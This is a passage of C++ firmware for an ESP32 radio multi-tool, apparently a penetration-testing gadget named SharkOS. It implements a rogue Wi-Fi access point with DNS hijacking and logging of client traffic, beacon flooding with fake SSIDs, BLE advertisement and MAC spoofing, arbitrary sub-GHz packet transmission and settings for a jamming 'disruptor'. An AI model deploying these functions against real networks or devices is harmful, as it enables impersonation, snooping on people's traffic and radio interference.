    int startIdx = 0;
    while (startIdx < (int)raw.length() && spoofCount < 4) {
      int comma = raw.indexOf(',', startIdx);
      String item = (comma < 0) ? raw.substring(startIdx) : raw.substring(startIdx, comma);
      item.trim();
      if (item.length() > 0) spoofSsids[spoofCount++] = item.substring(0, 32);
      if (comma < 0) break;
      startIdx = comma + 1;
    }
    if (spoofCount == 0) spoofSsids[spoofCount++] = "SharkOS-AP";
    if (spoofCount > 1) joinable = false;

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);

    if (joinable) {
      wifi_auth_mode_t auth = WIFI_AUTH_OPEN;
      if (sec == "WPA") auth = WIFI_AUTH_WPA_PSK;
      else if (sec == "WPA2") auth = WIFI_AUTH_WPA2_PSK;
      else if (sec == "WPA_WPA2") auth = WIFI_AUTH_WPA_WPA2_PSK;
      else if (sec == "WPA3") auth = WIFI_AUTH_WPA3_PSK;
      else if (sec == "WPA2_WPA3") auth = WIFI_AUTH_WPA2_WPA3_PSK;
      if (auth != WIFI_AUTH_OPEN && password.length() < 8) {
        password = String("sharkos123");
      }

      uint8_t protoMask = WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N;
      if (tech == "b") protoMask = WIFI_PROTOCOL_11B;
      else if (tech == "bg") protoMask = WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G;
      else if (tech == "n") protoMask = WIFI_PROTOCOL_11N;

      WiFi.softAPdisconnect(true);
      WiFi.mode(WIFI_AP);
      esp_wifi_set_protocol(WIFI_IF_AP, protoMask);
      WiFi.softAP(spoofSsids[0].c_str(), (auth == WIFI_AUTH_OPEN) ? nullptr : password.c_str(), spoofCh, 0, 4);

      wifi_config_t apCfg;
      if (esp_wifi_get_config(WIFI_IF_AP, &apCfg) == ESP_OK) {
        apCfg.ap.authmode = auth;
        esp_wifi_set_config(WIFI_IF_AP, &apCfg);
      }

      g_apSpooferActive = true;
      if (g_apEventId) { WiFi.removeEvent(g_apEventId); g_apEventId = 0; }
      g_apEventId = WiFi.onEvent([](WiFiEvent_t event, WiFiEventInfo_t info) {
        JsonDocument doc;
        JsonObject ev = doc["ap_event"].to<JsonObject>();
        ev["ts"] = millis();
        if (event == ARDUINO_EVENT_WIFI_AP_STACONNECTED) {
          char mac[18];
          const uint8_t *m = info.wifi_ap_staconnected.mac;
          snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
          ev["type"] = "JOIN";
          ev["mac"] = mac;
          ev["aid"] = info.wifi_ap_staconnected.aid;
        } else if (event == ARDUINO_EVENT_WIFI_AP_STADISCONNECTED) {
          char mac[18];
          const uint8_t *m = info.wifi_ap_stadisconnected.mac;
          snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
          ev["type"] = "LEAVE";
          ev["mac"] = mac;
          ev["reason"] = info.wifi_ap_stadisconnected.reason;
        } else if (event == ARDUINO_EVENT_WIFI_AP_STAIPASSIGNED) {
          ev["type"] = "DHCP_IP";
          ev["ip"] = IPAddress(info.wifi_ap_staipassigned.ip.addr).toString();
        } else {
          return;
        }
        String out; serializeJson(doc, out);
        notifyStatus(out.c_str());
      });

      if (spoofRecord) {
        wifiCapHead = 0;
        wifiCapTail = 0;
        esp_wifi_set_promiscuous_rx_cb(wifiCaptureRxCb);
        esp_wifi_set_promiscuous(true);
      }

      if (spoofCaptive) {
        g_captiveDns.begin(53);
        g_captiveHttp.begin();
        g_captiveActive = true;
      }

      start_active_scan_internal(SCAN_WIFI_SPOOFER, [](){
        if (g_captiveActive) {
          int dnsLen = g_captiveDns.parsePacket();
          if (dnsLen >= 12 && dnsLen <= 256) {
            uint8_t dnsBuf[300];
            int nRead = g_captiveDns.read(dnsBuf, sizeof(dnsBuf) - 32);
            if (nRead >= 12) {
              // Extract QNAME host string safely
              String host = "";
              int pos = 12;
              while (pos < nRead && dnsBuf[pos] > 0 && dnsBuf[pos] < 64 && (pos + 1 + dnsBuf[pos]) < nRead) {
                if (host.length() > 0) host += ".";
                for (int k = 0; k < dnsBuf[pos]; k++) host += (char)dnsBuf[pos + 1 + k];
                pos += 1 + dnsBuf[pos];
              }
              // Emit DNS telemetry event
              if (host.length() > 0) {
                JsonDocument ddoc;
                JsonObject ev = ddoc["ap_event"].to<JsonObject>();
                ev["ts"] = millis();
                ev["type"] = "DNS_QUERY";
                ev["host"] = host;
                String dOut; serializeJson(ddoc, dOut);
                notifyStatus(dOut.c_str());
              }
              // Reply pointing A record -> 192.168.4.1
              dnsBuf[2] = 0x81; dnsBuf[3] = 0x80;
              dnsBuf[6] = 0x00; dnsBuf[7] = 0x01; // ANCOUNT=1
              dnsBuf[8] = 0x00; dnsBuf[9] = 0x00;
              dnsBuf[10] = 0x00; dnsBuf[11] = 0x00;
              uint8_t ans[16] = { 0xC0, 0x0C, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3C, 0x00, 0x04, 192, 168, 4, 1 };
              memcpy(dnsBuf + nRead, ans, sizeof(ans));
              g_captiveDns.beginPacket(g_captiveDns.remoteIP(), g_captiveDns.remotePort());
              g_captiveDns.write(dnsBuf, nRead + sizeof(ans));
              g_captiveDns.endPacket();
            }
          }
          WiFiClient cli = g_captiveHttp.available();
          if (cli) {
            unsigned long t0 = millis();
            String reqLine = "";
            String hostHdr = "";
            while (cli.connected() && (millis() - t0) < 120) {
              if (cli.available()) {
                String ln = cli.readStringUntil('\n');
                ln.trim();
                if (ln.length() == 0) break;
                if (reqLine.length() == 0) reqLine = ln.substring(0, 64);
                else if (ln.startsWith("Host:") || ln.startsWith("host:")) {
                  hostHdr = ln.substring(5); hostHdr.trim(); hostHdr = hostHdr.substring(0, 48);
                }
              }
            }
            cli.print("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nConnection: close\r\n\r\n<html><body><h2>SharkOS Captive Portal</h2><p>Connected to SharkOS Test AP</p></body></html>");
            cli.stop();
            if (reqLine.length() > 0) {
              JsonDocument hdoc;
              JsonObject ev = hdoc["ap_event"].to<JsonObject>();
              ev["ts"] = millis();
              ev["type"] = "HTTP_REQ";
              ev["req"] = reqLine;
              if (hostHdr.length() > 0) ev["host"] = hostHdr;
              String hOut; serializeJson(hdoc, hOut);
              notifyStatus(hOut.c_str());
            }
          }
        }
        if (!spoofRecord) return;
        int count = 0;
        JsonDocument doc;
        JsonArray frames = doc["wifi_capture"].to<JsonObject>()["frames"].to<JsonArray>();
        while (wifiCapTail != wifiCapHead && count < 6) {
          WifiCapFrame &f = wifiCapRing[wifiCapTail];
          JsonObject fo = frames.add<JsonObject>();
          fo["t"] = f.ts;
          char srcMac[18], dstMac[18];
          snprintf(srcMac, sizeof(srcMac), "%02X:%02X:%02X:%02X:%02X:%02X",
                   f.src[0], f.src[1], f.src[2], f.src[3], f.src[4], f.src[5]);
          snprintf(dstMac, sizeof(dstMac), "%02X:%02X:%02X:%02X:%02X:%02X",
                   f.dst[0], f.dst[1], f.dst[2], f.dst[3], f.dst[4], f.dst[5]);
          fo["src"] = srcMac;
          fo["dst"] = dstMac;
          fo["proto"] = (f.type == 0) ? "MGMT" : ((f.type == 1) ? "CTRL" : "DATA");
          fo["sub"] = f.subtype;
          fo["len"] = f.len;
          fo["rssi"] = f.rssi;
          fo["ch"] = f.channel;
          fo["info"] = wifiSubtypeName(f.type, f.subtype);
          String hexStr;
          hexStr.reserve(f.previewLen * 2);
          for (uint8_t k = 0; k < f.previewLen; k++) {
            char hx[3];
            snprintf(hx, sizeof(hx), "%02X", f.preview[k]);
            hexStr += hx;
          }
          fo["hex"] = hexStr;
          wifiCapTail = (wifiCapTail + 1) % WCAP_RING_SIZE;
          count++;
        }
        if (count > 0) {
          String s; serializeJson(doc, s);
          notifyStatus(s.c_str());
        }
      }, 250, "wifi_spoofer");

      String resp = String("{\"wifi_spoofer\":{\"active\":true,\"joinable\":true,\"ssid\":\"") + spoofSsids[0] +
                    "\",\"sec\":\"" + sec + "\",\"tech\":\"" + tech + "\",\"ch\":" + String(spoofCh) +
                    ",\"record\":" + (spoofRecord ? "true" : "false") + "}}";
      bluetooth_send_response_internal(resp);
      return;
    }

    if (WiFi.getMode() == WIFI_MODE_NULL) WiFi.mode(WIFI_STA);
    else if (WiFi.getMode() == WIFI_AP) WiFi.mode(WIFI_AP_STA);
    esp_wifi_set_channel(spoofCh, WIFI_SECOND_CHAN_NONE);
    start_active_scan_internal(SCAN_WIFI_SPOOFER, [](){
      esp_wifi_set_channel(spoofCh, WIFI_SECOND_CHAN_NONE);
      wifi_interface_t wif = (WiFi.getMode() == WIFI_AP || WiFi.getMode() == WIFI_AP_STA) ? WIFI_IF_AP : WIFI_IF_STA;
      for (int idx = 0; idx < spoofCount; idx++) {
        const String &s = spoofSsids[idx];
        uint8_t pkt[128];
        size_t sLen = s.length();
        if (sLen > 32) sLen = 32;
        uint8_t mac[6] = { 0x02, 0x53, 0x48, 0x4B, 0x00, (uint8_t)(0x10 + idx) };
        memset(pkt, 0, sizeof(pkt));
        pkt[0] = 0x80; pkt[1] = 0x00;
        memset(pkt + 4, 0xFF, 6);
        memcpy(pkt + 10, mac, 6);
        memcpy(pkt + 16, mac, 6);
        pkt[32] = 0x64; pkt[33] = 0x00;
        pkt[34] = 0x01; pkt[35] = 0x04;
        size_t pos = 36;
        pkt[pos++] = 0x00; pkt[pos++] = (uint8_t)sLen;
        memcpy(pkt + pos, s.c_str(), sLen); pos += sLen;
        const uint8_t rates[] = { 0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24, 0x03, 0x01, spoofCh };
        memcpy(pkt + pos, rates, sizeof(rates)); pos += sizeof(rates);
        esp_wifi_80211_tx(wif, pkt, pos, true);
      }
    }, 100, "wifi_spoofer");
    String resp = String("{\"wifi_spoofer\":{\"active\":true,\"joinable\":false,\"count\":") + String(spoofCount) + ",\"ch\":" + String(spoofCh) + "}}";
    bluetooth_send_response_internal(resp);
    return;
  }

  if (key == CMD_JAMMER_DETECT_START) {
    static int s_jamThresh = -62;
    s_jamThresh = params ? ((*params)["thresh_dbm"] | -62) : -62;
    bool recal = params ? ((*params)["recalibrate"] | false) : false;
    String first = jammerDetectScanOnce(s_jamThresh, recal);
    notifyStatus(first.c_str());
    start_active_scan_internal(SCAN_JAMMER_DETECT, [](){
      String out = jammerDetectScanOnce(s_jamThresh, false);
      notifyStatus(out.c_str());
    }, 1250, "jammer_detect");
    bluetooth_send_response_internal("jammer.detect:started");
    return;
  }

  // Fallback: no background task for this key
  bluetooth_send_response_internal(String(key + String(":start-not-supported")));
}

static void stop_scan_for_key(const String &key) {
  scanningRadio = false;
  if (activeScan == SCAN_NONE) {
    esp_wifi_set_promiscuous(false);
    bluetooth_send_response_internal(String("{\"scan_stopped\":true,\"key\":\"") + key + "\"}");
    return;
  }

  bool matches = false;
  if ((key == CMD_WIFI_SNIFFER_STOP) && activeScan == SCAN_WIFI_SNIFFER) matches = true;
  if ((key == CMD_WIFI_CAPTURE_STOP) && activeScan == SCAN_WIFI_CAPTURE) matches = true;
  if ((key == CMD_WIFI_SPOOFER_STOP) && activeScan == SCAN_WIFI_SPOOFER) matches = true;
  if ((key == CMD_BLE_SCAN_STOP) && activeScan == SCAN_BLE) matches = true;
  if ((key == CMD_SUBGHZ_READ_STOP) && activeScan == SCAN_SUBGHZ) matches = true;
  if ((key == CMD_SUBGHZ_RECORD_STOP) && activeScan == SCAN_SUBGHZ) matches = true;
  if ((key == CMD_NRF_SCAN_STOP) && activeScan == SCAN_NRF) matches = true;
  if ((key == CMD_OSCILLOSCOPE_STOP) && activeScan == SCAN_OSCILLOSCOPE) matches = true;
  if ((key == CMD_I2C_SCAN_STOP) && activeScan == SCAN_I2C) matches = true;
  if ((key == CMD_NFC_POLL_STOP) && activeScan == SCAN_NFC_POLL) matches = true;
  if ((key == CMD_SENSOR_STREAM_STOP) && activeScan == SCAN_SENSOR_STREAM) matches = true;
  if ((key == CMD_GPIO_MONITOR_STOP) && activeScan == SCAN_GPIO_MONITOR) matches = true;
  if ((key == CMD_STATUS_REPORT_STOP) && activeScan == SCAN_STATUS_REPORT) matches = true;
  if ((key == CMD_JAMMER_DETECT_STOP) && activeScan == SCAN_JAMMER_DETECT) matches = true;

  if (!matches) {
    // If a different scan is active, stop it and report the change
    stop_active_scan_internal();
    bluetooth_send_response_internal("scan:stopped-other");
    return;
  }

  stop_active_scan_internal();
  bluetooth_send_response_internal(String(key + String(":stopped")));
}

bool events_validate_topic(const String &payload) {
  // Accept either existing BleMessage JSON (contains "Command") or
  // a simple JSON/payload with a `command` field that matches commands.h.
  JsonDocument doc;
  auto err = deserializeJson(doc, payload);
  if (!err) {
    if (doc.containsKey("Command")) return true; // legacy firmware command
    if (doc.containsKey("command")) {
      const char* key = doc["command"];
      if (!key) return false;
      // check against known command constants
      for (unsigned int i = 0; i < SHARKOS_BT_COMMAND_COUNT; ++i) {
        if (strcmp(key, SHARKOS_BT_COMMANDS[i]) == 0) return true;
      }
      return false;
    }
  }

  // Not JSON? accept plain-string commands if they match constants
  String trimmed = payload;
  trimmed.trim();
  for (unsigned int i = 0; i < SHARKOS_BT_COMMAND_COUNT; ++i) {
    if (trimmed == String(SHARKOS_BT_COMMANDS[i])) return true;
  }
  return false;
}

// Helper: send a BLE response. If `inReplyTo` is provided we wrap the
// payload so the client can correlate the reply to a request id. Falls back
// to the existing `notifyStatus` for plain strings.
static void bluetooth_send_response_internal(const String &payload, const String &inReplyTo) {
  if (inReplyTo.length() == 0) {
    // preserve existing simple text-notify behavior
    notifyStatus(payload.c_str());
    return;
  }

  JsonDocument out;
  out["Response"] = payload;
  out["inReplyTo"] = inReplyTo;
  String outStr;
  serializeJson(out, outStr);
  notifyStatus(outStr.c_str());
}

// Public wrapper matching prototype in events.h
void bluetooth_send_response(const String &payload, const String &inReplyTo) {
  bluetooth_send_response_internal(payload, inReplyTo);
}

// Legacy JSON 'Command' handler (moved from other firmware files). This now
// runs in events context and will call the same handlers as dispatch_command_key
// when possible.
void handleBLECommand(const String &jsonCmd) {
  Serial.print("Handling BLE command (legacy JSON): "); Serial.println(jsonCmd);

  JsonDocument doc;
  auto err = deserializeJson(doc, jsonCmd);
  if (err) {
    Serial.print("JSON parse error: "); Serial.println(err.c_str());
    notifyStatus("ERROR:json_parse");
    return;
  }

  // allow optional correlation id at top level and echo it back on replies
  String correlationId = String();
  if (doc.containsKey("id")) {
    const char *cid = doc["id"];
    if (cid) correlationId = String(cid);
  }
  if (doc.containsKey("requestId")) {
    const char *cid = doc["requestId"];
    if (cid && correlationId.length() == 0) correlationId = String(cid);
  }

  // If this is the legacy 'Command' object, handle well-known subcommands
  if (doc.containsKey("Command")) {
    JsonObject cmdObj = doc["Command"].as<JsonObject>();
    if (cmdObj.isNull()) {
      bluetooth_send_response_internal("ERROR:invalid_command", correlationId);
      return;
    }

    // single key expected inside Command e.g. { "StartRadioScan": { ... } }
    if (cmdObj.size() == 0) {
      bluetooth_send_response_internal("ERROR:empty_command", correlationId);
      return;
    }
    auto it = cmdObj.begin();
    const char *cmdType = (it != cmdObj.end()) ? it->key().c_str() : nullptr;

    if (strcmp(cmdType, "StartRadioScan") == 0) {
      JsonObject params = cmdObj["StartRadioScan"].as<JsonObject>();
      if (params.containsKey("frequency")) scanFrequency = params["frequency"];
      if (params.containsKey("modulation")) {
        set_scan_modulation_pair(String((const char*)params["modulation"]), String((const char*)params["modulation"]));
      }
      scanningRadio = true;
      Serial.println("Starting radio scan (legacy)");
      bluetooth_send_response_internal("radio_scan:started", correlationId);
      return;
    }

    if (strcmp(cmdType, "StopRadioScan") == 0) {
      scanningRadio = false;
      Serial.println("Stopping radio scan (legacy)");
      bluetooth_send_response_internal("radio_scan:stopped", correlationId);
      return;
    }

    if (strcmp(cmdType, "ReadNfc") == 0) {
      readingNfc = true;
      bluetooth_send_response_internal("nfc_read:started", correlationId);
      return;
    }

    if (strcmp(cmdType, "WriteNfc") == 0) {
      JsonObject nObj = cmdObj["WriteNfc"].as<JsonObject>();
      String text = (!nObj.isNull() && nObj.containsKey("text")) ? nObj["text"].as<String>() : String("SHRK");
      digitalWrite(CC1101_1_CS, HIGH);
      digitalWrite(CSN1_PIN, HIGH);
      uint8_t uid[7]; uint8_t uidLen = 0;
      bool ok = false;
      if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLen, 1200)) {
        uint8_t pageBuf[4] = {0, 0, 0, 0};
        for (int i = 0; i < 4 && i < (int)text.length(); i++) pageBuf[i] = (uint8_t)text[i];
        ok = nfc.ntag2xx_WritePage(4, pageBuf);
      }
      digitalWrite(PN532SS_PIN, HIGH);
      bluetooth_send_response_internal(ok ? "nfc_write:ok" : "ERROR:no_tag_or_write_fail", correlationId);
      return;
    }

    if (strcmp(cmdType, "SendIr") == 0) {
      JsonObject irObj = cmdObj["SendIr"].as<JsonObject>();
      // payload is implementation-dependent; forward to existing helper if present
      if (irObj.containsKey("IrData")) {
        String payload = String((const char*)irObj["IrData"]);
        irSend(payload);
        bluetooth_send_response_internal("ir_send:ok", correlationId);
      } else {
        bluetooth_send_response_internal("ERROR:ir_missing_data", correlationId);
      }
      return;
    }

    if (strcmp(cmdType, "GetStatus") == 0) {
      send_status_snapshot_protobuf();
      bluetooth_send_response_internal("status.info:ok", correlationId);
      return;
    }

    // unknown legacy command
    bluetooth_send_response_internal("ERROR:unknown_command", correlationId);
    return;
  }

  // If not a legacy Command object, treat as invalid for this path
  bluetooth_send_response_internal("ERROR:invalid_message", correlationId);
}

// Dispatch a plain command key (matches commands.h). This runs in main loop
// context and may call existing functions or set flags.
static void dispatch_command_key(const String &key, const JsonObject *params = nullptr) {
  // BLE scanner
  if (key == CMD_BLE_SCAN_START) { start_scan_for_key(String(CMD_BLE_SCAN_START), params); return; }
  if (key == CMD_BLE_SCAN_STOP)  { stop_scan_for_key(String(CMD_BLE_SCAN_STOP)); return; }

  // BLE emulator & connectionless fan-remote blaster
  if (key == CMD_BLE_EMULATE_START || key == CMD_BLE_BLAST) {
    String name, serviceUuid, manufacturerHex, mac, rawHex;
    bool spoofMac = false;
    bool maxPower = (key == CMD_BLE_BLAST);
    uint32_t durationMs = 0;
    uint16_t goes = (key == CMD_BLE_BLAST) ? 1 : 0;
    if (params) {
      if (params->containsKey("name"))         name            = (*params)["name"].as<String>();
      if (params->containsKey("service_uuid")) serviceUuid     = (*params)["service_uuid"].as<String>();
      if (params->containsKey("manufacturer")) manufacturerHex = (*params)["manufacturer"].as<String>();
      if (params->containsKey("mac"))          mac             = (*params)["mac"].as<String>();
      else if (params->containsKey("address")) mac             = (*params)["address"].as<String>();
      if (params->containsKey("spoof_mac"))    spoofMac        = (*params)["spoof_mac"].as<bool>();
      if (params->containsKey("max_power"))    maxPower        = (*params)["max_power"].as<bool>();
      if (params->containsKey("raw_hex"))      rawHex          = (*params)["raw_hex"].as<String>();
      if (params->containsKey("duration_ms"))  durationMs      = (*params)["duration_ms"].as<uint32_t>();
      if (params->containsKey("goes"))         goes            = (*params)["goes"].as<uint16_t>();
    }
    if (key == CMD_BLE_BLAST && goes == 0 && durationMs == 0) goes = 1;
    String resp = ble_emulate_start(name, serviceUuid, manufacturerHex, mac, spoofMac, rawHex, durationMs, goes, maxPower);
    bluetooth_send_response_internal(resp);
    return;
  }
  if (key == CMD_BLE_EMULATE_STOP) {
    String resp = ble_emulate_stop();
    bluetooth_send_response_internal(resp);
    return;
  }
  if (key == CMD_JAMMER_DETECT_START) { start_scan_for_key(String(CMD_JAMMER_DETECT_START), params); return; }
  if (key == CMD_JAMMER_DETECT_STOP)  { stop_scan_for_key(String(CMD_JAMMER_DETECT_STOP)); return; }
  if (key == CMD_JAMMER_DETECT_ONCE) {
    int thresh = params ? ((*params)["thresh_dbm"] | -62) : -62;
    bool recal = params ? ((*params)["recalibrate"] | false) : false;
    String out = jammerDetectScanOnce(thresh, recal, true);
    bluetooth_send_response_internal(out);
    return;
  }

  // Wi‑Fi scan / sniffer
  if (key == CMD_WIFI_SCAN_START || key == CMD_WIFI_CHANNEL_SCAN) {
        // channel-scan is exactly the same operation on the device side;
        // the UI decides how to plot the results.
        
        // Parse optional parameters from run_action()
        wifi_scan_channel = 0;
        wifi_scan_5ghz = false;
        if (params) {
          if (params->containsKey("channel")) {
             int c = (*params)["channel"].as<int>();
             if (c > 0) wifi_scan_channel = c;
          }
          if (params->containsKey("band")) {
            // "2.4" or "5"
            String b = (*params)["band"].as<String>();
            if (b == "5") wifi_scan_5ghz = true;
          }
        }
        
        // Mark as scanning so runWifiBleScanTasks picks it up
        scanningRadio = true;
        set_scan_modulation_single("WIFI");

        // trigger immediate scan (sync) to ensure user sees results quickly?
        // Or rely on background task. Background task is better.
        // runWifiBleScanTasks() runs every 2s.
        bluetooth_send_response_internal("wifi.scan:started");
        return;
    }
    if (key == CMD_WIFI_SCAN_STOP) {
      scanningRadio = false;
      set_scan_modulation_single("");
      stop_active_scan_internal();
      WiFi.scanDelete();
      bluetooth_send_response_internal("wifi.scan:stopped");
      return;
    }
  if (key == CMD_WIFI_SNIFFER_START) { start_scan_for_key(String(CMD_WIFI_SNIFFER_START), params); return; }
  if (key == CMD_WIFI_SNIFFER_STOP)  { stop_scan_for_key(String(CMD_WIFI_SNIFFER_STOP)); return; }
  if (key == CMD_WIFI_CAPTURE_START) { start_scan_for_key(String(CMD_WIFI_CAPTURE_START), params); return; }
  if (key == CMD_WIFI_CAPTURE_STOP)  { stop_scan_for_key(String(CMD_WIFI_CAPTURE_STOP)); return; }

  // nRF (2.4GHz)
  if (key == CMD_NRF_SCAN_START) { start_scan_for_key(String(CMD_NRF_SCAN_START), params); return; }
  if (key == CMD_NRF_SCAN_STOP)  { stop_scan_for_key(String(CMD_NRF_SCAN_STOP)); return; }

  // Sub‑GHz (CC1101/LoRa)
  if (key == CMD_SUBGHZ_SET_MOD_ONE) {
    if (params && params->containsKey("modulation")) {
      String m = (*params)["modulation"].as<String>();
      ModulationType mt = modulationFromString(m);
      if (cc1101Tx && mt != MOD_UNKNOWN) {
        cc1101Tx->setModulation(m);
        set_scan_modulation_index(0, m);
      }
    }
    bluetooth_send_response_internal("subghz.mod.one:ok");
    return;
  }
  if (key == CMD_SUBGHZ_SET_MOD_TWO) {
    if (params && params->containsKey("modulation")) {
      String m = (*params)["modulation"].as<String>();
      ModulationType mt = modulationFromString(m);
      if (cc1101Tx2 && mt != MOD_UNKNOWN) {
        cc1101Tx2->setModulation(m);
        set_scan_modulation_index(1, m);
      }
    }
    bluetooth_send_response_internal("subghz.mod.two:ok");
    return;
  }
  if (key == CMD_SUBGHZ_SET_TOP_FREQ) {
    if (params && params->containsKey("frequency")) {
      float f = (*params)["frequency"].as<float>();
      int radio = params->containsKey("radio") ? (*params)["radio"].as<int>() : 1;
      if (f > 0.0f) {
        if (radio == 2) {
          if (cc1101Tx2) cc1101Tx2->setTopFrequency(f);
        } else {
          if (cc1101Tx) cc1101Tx->setTopFrequency(f);
        }
      }
    }
    bluetooth_send_response_internal("subghz.top.freq:ok");
    return;
  }
  if (key == CMD_SUBGHZ_PACKET_SEND) {
    if (sdr_get_phase() != SDR_PHASE_IDLE) {
      String msg = String("{\"ok\":false,\"err\":\"radio_unavailable\",\"radio\":\"subghz\",\"reason\":\"busy:") + sdr_get_phase_name() + "\"}";
      bluetooth_send_response_internal(msg);
      return;
    }
    float txFreq = 433.0f;
    String txMod = "OOK";
    String txDataHex = "";

    if (params) {
      if (params->containsKey("frequency_mhz"))
        txFreq = (*params)["frequency_mhz"].as<float>();
      else if (params->containsKey("frequency_khz"))
        txFreq = (*params)["frequency_khz"].as<float>() / 1000.0f;
      if (params->containsKey("modulation"))
        txMod = (*params)["modulation"].as<String>();
      if (params->containsKey("data"))
        txDataHex = (*params)["data"].as<String>();
    }
    if (!std::isfinite(txFreq) || txFreq < 300.0f || txFreq > 928.0f) {
      bluetooth_send_response_internal("{\"ok\":false,\"err\":\"invalid_param\",\"field\":\"frequency_mhz\",\"reason\":\"must be 300-928\"}");
      return;
    }
    if (txDataHex.length() < 2 || txDataHex.length() > 256) {
      bluetooth_send_response_internal("{\"ok\":false,\"err\":\"invalid_param\",\"field\":\"data\",\"reason\":\"hex len 2-256\"}");
      return;
    }

    stop_active_scan_internal();
    scanningRadio = false;
    disruptorActive = String("none");

    bool useLora = txMod.equalsIgnoreCase("LoRa");
    if (!useLora) {
      uint8_t ver = cc1101_driver_1.SpiReadStatus(0x31);
      if (ver != 0x14 && ver != 0x04) {
        char buf[128];
        snprintf(buf, sizeof(buf), "{\"ok\":false,\"err\":\"radio_unavailable\",\"radio\":\"cc1101\",\"reason\":\"spi_version_0x%02X\"}", ver);
        bluetooth_send_response_internal(String(buf));
        return;
      }
    }
    int dataLen = txDataHex.length() / 2;
    uint8_t txBuf[128];
    if (dataLen > 128) dataLen = 128;

    for (int i = 0; i < dataLen; i++) {
      char h[3] = { txDataHex.charAt(i*2), txDataHex.charAt(i*2+1), 0 };
      txBuf[i] = (uint8_t)strtol(h, NULL, 16);
    }

    Serial.printf("[PacketSend] freq=%.3f mod=%s len=%d\n", txFreq, txMod.c_str(), dataLen);

    if (useLora) {
      int16_t st = loraSmartBegin(txFreq);
      if (st == RADIOLIB_ERR_NONE) {
        lora.clearIrqFlags(RADIOLIB_SX126X_IRQ_ALL);
        int16_t txSt = lora.startTransmit(txBuf, dataLen);
        bool txOk = false;
        if (txSt == RADIOLIB_ERR_NONE) {
          unsigned long t0 = millis();
          while (millis() - t0 < 900) {
            uint32_t irq = lora.getIrqFlags();
            if (irq != 0xFFFF && (irq & RADIOLIB_SX126X_IRQ_TX_DONE)) { txOk = true; break; }
            delay(5);
          }
          lora.finishTransmit();
        }
        lora.standby();
        digitalWrite(LORA_NSS, HIGH);
        Serial.printf("[PacketSend] LoRa startTx=%d txDone=%d\n", txSt, (int)txOk);
        bluetooth_send_response_internal(txOk ? "{\"subghz_tx\":{\"ok\":true,\"mod\":\"LoRa\"}}" : "{\"subghz_tx\":{\"ok\":false,\"err\":\"lora_tx_fail\"}}");
      } else {
        digitalWrite(LORA_NSS, HIGH);
        Serial.printf("[PacketSend] LoRa begin FAIL state=%d\n", st);
        bluetooth_send_response_internal("{\"subghz_tx\":{\"ok\":false,\"err\":\"lora_init_fail\"}}");
      }
    } else {
      extern bool cc1101TransmitPacket(ELECHOUSE_CC1101 &drv, int gdo0pin, float freqMhz,
                                       const String &mod, const uint8_t *buf, int len);
      bool ok = cc1101TransmitPacket(cc1101_driver_1, CC1101_1_GDO0, txFreq, txMod, txBuf, dataLen);
      Serial.printf("[PacketSend] CC1101 TX %s\n", ok ? "complete" : "fail");
      bluetooth_send_response_internal(ok ? "{\"subghz_tx\":{\"ok\":true}}" : "{\"subghz_tx\":{\"ok\":false,\"err\":\"cc1101_tx_fail\"}}");
    }
    return;
  }
  if (key == CMD_SUBGHZ_TEST) {
    Serial.println("[SubGhzTest] CMD_SUBGHZ_TEST received — stopping active scans & starting loopback test...");
    stop_active_scan_internal();
    scanningRadio = false;
    disruptorActive = String("none");
    String result = performCc1101TestDetailed();
    Serial.printf("[SubGhzTest] BLE result: %s\n", result.c_str());
    bluetooth_send_response_internal(result);
    return;
  }
  if (key == CMD_SUBGHZ_SET_BOT_FREQ) {
    if (params && params->containsKey("frequency")) {
      float f = (*params)["frequency"].as<float>();
      int radio = params->containsKey("radio") ? (*params)["radio"].as<int>() : 1;
      if (f > 0.0f) {
        if (radio == 2) {
          if (cc1101Tx2) cc1101Tx2->setBotFrequency(f);
        } else {
          if (cc1101Tx) cc1101Tx->setBotFrequency(f);
        }
      }
    }
    bluetooth_send_response_internal("subghz.bot.freq:ok");
    return;
  }
  if (key == CMD_SUBGHZ_READ_START) { start_scan_for_key(String(CMD_SUBGHZ_READ_START), params); return; }
  if (key == CMD_SUBGHZ_READ_STOP)  { stop_scan_for_key(String(CMD_SUBGHZ_READ_STOP)); return; }

  // Sub-GHz packet sniffer (record)
  if (key == CMD_SUBGHZ_RECORD_START) { start_scan_for_key(String(CMD_SUBGHZ_RECORD_START), params); return; }
  if (key == CMD_SUBGHZ_RECORD_STOP)  { stop_scan_for_key(String(CMD_SUBGHZ_RECORD_STOP)); return; }

  // Sub-GHz disruptor: save configuration but do not immediately start hardware
  if (key == CMD_SUBGHZ_DISRUPTOR_START) {
    // params: { radio1: { start_freq|freq, stop_freq, mod, power }, radio2: {...} }
    bool r1ok = false, r2ok = false;
    if (params && params->containsKey("radio1") && !(*params)["radio1"].isNull()) {
      JsonObject r1 = (*params)["radio1"].as<JsonObject>();
      float startf = 433.0f;
      if (r1.containsKey("start_freq")) startf = r1["start_freq"].as<float>();
      else if (r1.containsKey("frequency")) startf = r1["frequency"].as<float>();
      else if (r1.containsKey("freq")) startf = r1["freq"].as<float>();
      float stopf = startf;
      if (r1.containsKey("stop_freq")) stopf = r1["stop_freq"].as<float>();

      // power: accept numeric mapping 0/1/2 or string
      String pstr = String("LOW");
      if (r1.containsKey("power")) {
        int pi = -999;
        // try numeric
        pi = r1["power"] | -999;
        if (pi == -999) {
          const char *ps = r1["power"];
          if (ps) pstr = String(ps);
        } else {
          if (pi <= 0) pstr = String("LOW");
          else if (pi == 1) pstr = String("MID");
          else pstr = String("MAX");
        }
      }

      disruptor_radio1_start_mhz = startf;
      disruptor_radio1_stop_mhz = stopf;
      disruptor_radio1_power = pstr;
      Serial.printf("[Disruptor] Saved Radio1 start=%.3f stop=%.3f power=%s\n", startf, stopf, pstr.c_str());
      r1ok = true;
    }
